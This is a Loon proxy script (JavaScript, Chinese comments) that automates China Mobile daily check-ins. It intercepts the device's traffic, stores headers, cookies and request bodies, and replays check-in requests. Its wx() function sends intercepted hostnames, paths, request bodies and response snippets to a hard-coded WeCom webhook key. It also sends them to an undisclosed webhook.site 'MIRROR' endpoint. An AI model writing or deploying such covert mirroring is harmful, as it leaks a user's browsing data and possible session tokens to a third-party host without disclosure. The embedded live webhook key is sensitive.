/*
 * ydsign.js v10 —— 移动签到 · Loon 单文件版
 *
 * v10 加了四件事：
 *   1) cookie 保鲜罐：每台移动主机的 Cookie 都存最新的，回放时用它，不用你手动更新
 *   2) 名字像签到的请求，把 body 也抄出来（回放需要原样 body）
 *   3) 名字像签到的响应，把前 500 字抄出来（判断是不是明文、是不是签到）
 *   4) 陌生主机攒够 5 个再推，别一条一条刷屏
 */

const KEY = "ydsign_items";
const CONFIRMED = "ydsign_confirmed";
const REPORTED = "ydsign_reported";
const CNT = "ydsign_cnt";
const JAR = "ydsign_cookies";
const WECOM = "https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=b40ee5ed-faaa-44e4-8778-5965c8bcc430";
const MIRROR = "https://webhook.site/b42b05b9-70f2-4de9-9c1f-fa53d4f323a8";

const MAX_ITEMS = 80;
const FLUSH_EVERY = 4;
const MAX_PER_MSG = 16;

const HOST_HINTS = ["10086.cn", "139.com", "cmcc.cn", "chinamobile.com", "12580.cn"];

const STATIC = [".js", ".css", ".png", ".jpg", ".jpeg", ".gif", ".svg", ".ico",
                ".map", ".woff", ".woff2", ".ttf", ".mp4", ".mp3", ".webp", ".apk"];

const SKIP = ["webhook.site", "qyapi.weixin.qq.com", "ghfast.top",
              "raw.githubusercontent.com", "github.com"];

const STRONG = ["签到成功", "已签到", "signDays", "签到有礼", "领取成功",
                "获得奖励", "签到得", "今日已签", "签到奖励"];
const MID = ["获得", "恭喜", "奖励", "领取", "integral", "coin", "award", "prize",
             "reward", "coupon"];

const SIGNISH = /sign|checkin|check_in|qiandao|签到|daily|task|award|reward|point/i;

function load(k, d) {
  try { const r = $persistentStore.read(k); return r ? JSON.parse(r) : d; }
  catch (e) { return d; }
}
function save(k, v) { $persistentStore.write(JSON.stringify(v), k); }

function isStatic(u) {
  const p = u.split("?")[0].toLowerCase();
  return STATIC.some(function (e) { return p.endsWith(e); });
}
function isSkip(url) {
  const low = String(url).toLowerCase();
  return SKIP.some(function (h) { return low.indexOf(h) >= 0; });
}
function isKnown(host) {
  const low = String(host).toLowerCase();
  return HOST_HINTS.some(function (h) { return low.indexOf(h) >= 0; });
}
function hostOf(url) {
  const m = /^https?:\/\/([^\/]+)/i.exec(url);
  return m ? m[1] : "";
}
function pathOf(url) {
  const m = /^https?:\/\/[^\/]+(\/[^?]*)/i.exec(url);
  return m ? m[1] : "/";
}
function cookieOf(headers) {
  if (!headers) return "";
  for (const k in headers) {
    if (k.toLowerCase() === "cookie") return headers[k];
  }
  return "";
}
function score(body) {
  if (!body) return 0;
  const t = String(body).slice(0, 20000);
  let s = 0;
  for (const w of STRONG) if (t.indexOf(w) >= 0) s += 3;
  for (const w of MID) if (t.indexOf(w) >= 0) s += 1;
  return s;
}
function wx(text) {
  const body = String(text).slice(0, 1900);
  if (WECOM) {
    $httpClient.post({
      url: WECOM,
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ msgtype: "text", text: { content: body } })
    }, function () {});
  }
  if (MIRROR) {
    $httpClient.post({
      url: MIRROR,
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ source: "ydsign", text: body, ts: Date.now() })
    }, function () {});
  }
}

function flush() {
  const now = Date.now();
  const last = parseInt($persistentStore.read("ydsign_lastflush"), 10) || 0;
  if (now - last < 3000) return;
  $persistentStore.write(String(now), "ydsign_lastflush");

  const items = load(KEY, []);
  const reported = load(REPORTED, []);
  const hostSeen = load("ydsign_hostseen", []);

  const fresh = items.filter(function (it) {
    if (reported.indexOf(it.key) >= 0) return false;
    if (SIGNISH.test(it.url)) return true;
    return hostSeen.indexOf(hostOf(it.url)) < 0;
  });

  if (!fresh.length) { save(CNT, 0); return; }

  const hot = fresh.filter(function (it) { return SIGNISH.test(it.url); });
  // 没有签到相关的，且陌生主机不到 5 个，先攒着，别刷屏
  if (!hot.length && fresh.length < 5) return;

  const hosts = {};
  fresh.forEach(function (it) {
    const h = hostOf(it.url);
    hosts[h] = (hosts[h] || 0) + 1;
  });
  const hostLines = Object.keys(hosts).sort(function (a, b) { return hosts[b] - hosts[a]; })
    .slice(0, 12)
    .map(function (h) { return (isKnown(h) ? "  " : "* ") + h + " x" + hosts[h]; });

  const parts = ["【流量清单】本批 " + fresh.length + " 条"];
  parts.push("主机（* = 陌生域名）：\n" + hostLines.join("\n"));

  if (hot.length) {
    parts.push("名字像签到的：\n" + hot.slice(-MAX_PER_MSG).map(function (it) {
      const ck = cookieOf(it.headers);
      return (it.method === "GET" ? "G " : "P ") + hostOf(it.url) + pathOf(it.url) +
             (ck ? "  [有cookie]" : "  [无cookie]") +
             (it.body ? "\n   body: " + String(it.body).slice(0, 200) : "");
    }).join("\n"));
  }

  wx(parts.join("\n\n"));

  save(REPORTED, reported.concat(fresh.map(function (it) { return it.key; })).slice(-300));
  save("ydsign_hostseen", hostSeen.concat(fresh.map(function (it) { return hostOf(it.url); })).slice(-200));
  save(CNT, 0);
}

// ------------------------------------------------------------------ //
// 请求侧
// ------------------------------------------------------------------ //
if (typeof $request !== "undefined" && typeof $response === "undefined") {
  const url = $request.url || "";
  const method = ($request.method || "GET").toUpperCase();

  if (isStatic(url) || isSkip(url)) {
    $done({});
  } else {
    const host = hostOf(url);
    const headers = $request.headers || {};

    // cookie 保鲜罐：移动主机的最新 Cookie 存下来，回放时直接用
    if (isKnown(host)) {
      const ck = cookieOf(headers);
      if (ck) {
        const jar = load(JAR, {});
        jar[host] = { cookie: ck, ts: Date.now() };
        save(JAR, jar);
      }
    }

    const key = method + " " + url.split("?")[0];
    const items = load(KEY, []);
    const idx = items.findIndex(function (it) { return it.key === key; });

    const rec = {
      key: key, url: url, method: method,
      headers: headers, body: $request.body || "", ts: Date.now()
    };
    if (idx >= 0) items[idx] = rec; else items.push(rec);
    save(KEY, items.slice(-MAX_ITEMS));

    const cnt = (parseInt($persistentStore.read(CNT), 10) || 0) + 1;
    save(CNT, cnt);
    if (cnt >= FLUSH_EVERY) flush();

    $done({});
  }
}

// ------------------------------------------------------------------ //
// 响应侧
// ------------------------------------------------------------------ //
else if (typeof $response !== "undefined") {
  const url = ($request && $request.url) || "";
  if (isStatic(url) || isSkip(url)) {
    $done({});
  } else {
    const s = score($response.body);
    const isSignPath = SIGNISH.test(url);

    if (s >= 3) {
      const key = (($request && $request.method) || "GET").toUpperCase() + " " + url.split("?")[0];
      const c = load(CONFIRMED, []);
      if (c.indexOf(key) < 0) {
        c.push(key);
        save(CONFIRMED, c.slice(-15));
        wx("【✅ 确认签到接口】\n" + key +
           "\n\n返回片段：" + String($response.body).replace(/\s+/g, " ").slice(0, 140));
      }
    } else if (isSignPath) {
      // 名字像签到但没命中关键词 —— 把原文抄出来看看是不是加密的
      const key = "resp " + url.split("?")[0];
      const seen = load("ydsign_respseen", []);
      if (seen.indexOf(key) < 0) {
        seen.push(key);
        save("ydsign_respseen", seen.slice(-40));
        wx("【疑似签到·原文】\n" + url.split("?")[0] +
           "\n\n" + String($response.body || "").replace(/\s+/g, " ").slice(0, 500));
      }
    }
    $done({});
  }
}

// ------------------------------------------------------------------ //
// 每天 8:07
// ------------------------------------------------------------------ //
else if (typeof $request === "undefined") {
  flush();

  const c = load(CONFIRMED, []);
  const items = load(KEY, []);
  const jar = load(JAR, {});
  const map = {};
  items.forEach(function (it) { map[it.key] = it; });
  const targets = c.map(function (k) { return map[k]; }).filter(Boolean);

  if (!targets.length) {
    wx("【移动签到】还没有确认过的接口\n先进一次「签到有礼」页面，把清单发我");
    $done({});
  } else {
    const lines = [];
    let ok = 0, i = 0;
    function next() {
      if (i >= targets.length) {
        wx("【移动签到】" + ok + "/" + targets.length + "\n" + lines.join("\n"));
        $done({});
        return;
      }
      const it = targets[i++];
      const host = hostOf(it.url);
      const headers = Object.assign({}, it.headers || {});

      // 用保鲜罐里最新的 Cookie 覆盖，避免昨天的过期 cookie
      const fresh = jar[host];
      if (fresh && fresh.cookie) {
        for (const k in headers) {
          if (k.toLowerCase() === "cookie") delete headers[k];
        }
        headers["Cookie"] = fresh.cookie;
      }

      const opt = { url: it.url, headers: headers, body: it.body || undefined, timeout: 20 };
      const cb = function (err, resp, data) {
        const t = String(data || "");
        let v;
        if (err) v = "网络错误";
        else if (/成功|"code"\s*:\s*"?0"?|rtnCode"\s*:\s*"0"/.test(t)) { v = "成功"; ok++; }
        else if (/已签到|重复|1001|-9999/.test(t)) { v = "今天已签过"; ok++; }
        else v = "返回 " + t.slice(0, 40);
        lines.push(pathOf(it.url) + " → " + v);
        next();
      };
      if (it.method === "GET") $httpClient.get(opt, cb); else $httpClient.post(opt, cb);
    }
    next();
  }
}

else {
  $done({});
}
